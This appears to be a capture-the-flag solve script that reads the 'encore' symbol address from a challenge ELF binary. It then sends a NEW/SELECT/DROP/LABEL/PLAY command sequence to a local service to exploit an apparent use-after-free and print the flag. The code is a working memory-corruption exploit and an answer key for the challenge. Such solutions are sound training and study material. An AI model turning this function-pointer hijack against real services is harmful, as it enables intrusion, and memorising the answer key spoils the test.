from __future__ import annotations

import argparse
import socket
import struct
from pathlib import Path


ROOT = Path(__file__).resolve().parents[1]


def elf_symbol(path: Path, wanted: str) -> int:
    blob = path.read_bytes()
    if blob[:4] != b"\x7fELF" or blob[4] != 2 or blob[5] != 1:
        raise ValueError("expected little-endian ELF64")
    section_offset = struct.unpack_from("<Q", blob, 0x28)[0]
    section_size = struct.unpack_from("<H", blob, 0x3A)[0]
    section_count = struct.unpack_from("<H", blob, 0x3C)[0]
    sections = []
    for index in range(section_count):
        off = section_offset + index * section_size
        name, kind, flags, addr, file_offset, size, link, info, align, entry_size = (
            struct.unpack_from("<IIQQQQIIQQ", blob, off)
        )
        sections.append(
            {
                "kind": kind,
                "offset": file_offset,
                "size": size,
                "link": link,
                "entry": entry_size,
            }
        )
    symtab = next(section for section in sections if section["kind"] == 2)
    strings = sections[symtab["link"]]
    string_blob = blob[strings["offset"] : strings["offset"] + strings["size"]]
    for off in range(
        symtab["offset"], symtab["offset"] + symtab["size"], symtab["entry"]
    ):
        name_offset, info, other, shndx, value, size = struct.unpack_from(
            "<IBBHQQ", blob, off
        )
        end = string_blob.find(b"\x00", name_offset)
        name = string_blob[name_offset:end].decode(errors="replace")
        if name == wanted:
            return value
    raise KeyError(wanted)


def receive_until(sock: socket.socket, marker: bytes) -> bytes:
    data = bytearray()
    while marker not in data:
        chunk = sock.recv(4096)
        if not chunk:
            break
        data.extend(chunk)
    return bytes(data)


def solve(host: str, port: int, binary: Path) -> str:
    encore = elf_symbol(binary, "encore")
    payload = struct.pack("<Q", encore) + b"owned-by-history\x00".ljust(32, b"\x00")
    assert len(payload) == 40
    with socket.create_connection((host, port), timeout=5) as sock:
        receive_until(sock, b"QUIT\n")
        commands = [
            b"NEW warmup\n",
            b"SELECT 0\n",
            b"DROP 0\n",
            f"LABEL 40 {payload.hex()}\n".encode(),
            b"PLAY\n",
        ]
        for command in commands:
            sock.sendall(command)
        sock.shutdown(socket.SHUT_WR)
        output = bytearray()
        while True:
            chunk = sock.recv(4096)
            if not chunk:
                break
            output.extend(chunk)
    for line in output.decode(errors="replace").splitlines():
        if line.startswith("CYBLTZ2026{") and line.endswith("}"):
            return line
    raise RuntimeError(output.decode(errors="replace"))


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("host", nargs="?", default="127.0.0.1")
    parser.add_argument("port", nargs="?", type=int, default=22013)
    parser.add_argument("--binary", type=Path, default=ROOT / "distrib" / "mic_check")
    args = parser.parse_args()
    print(solve(args.host, args.port, args.binary))


if __name__ == "__main__":
    main()
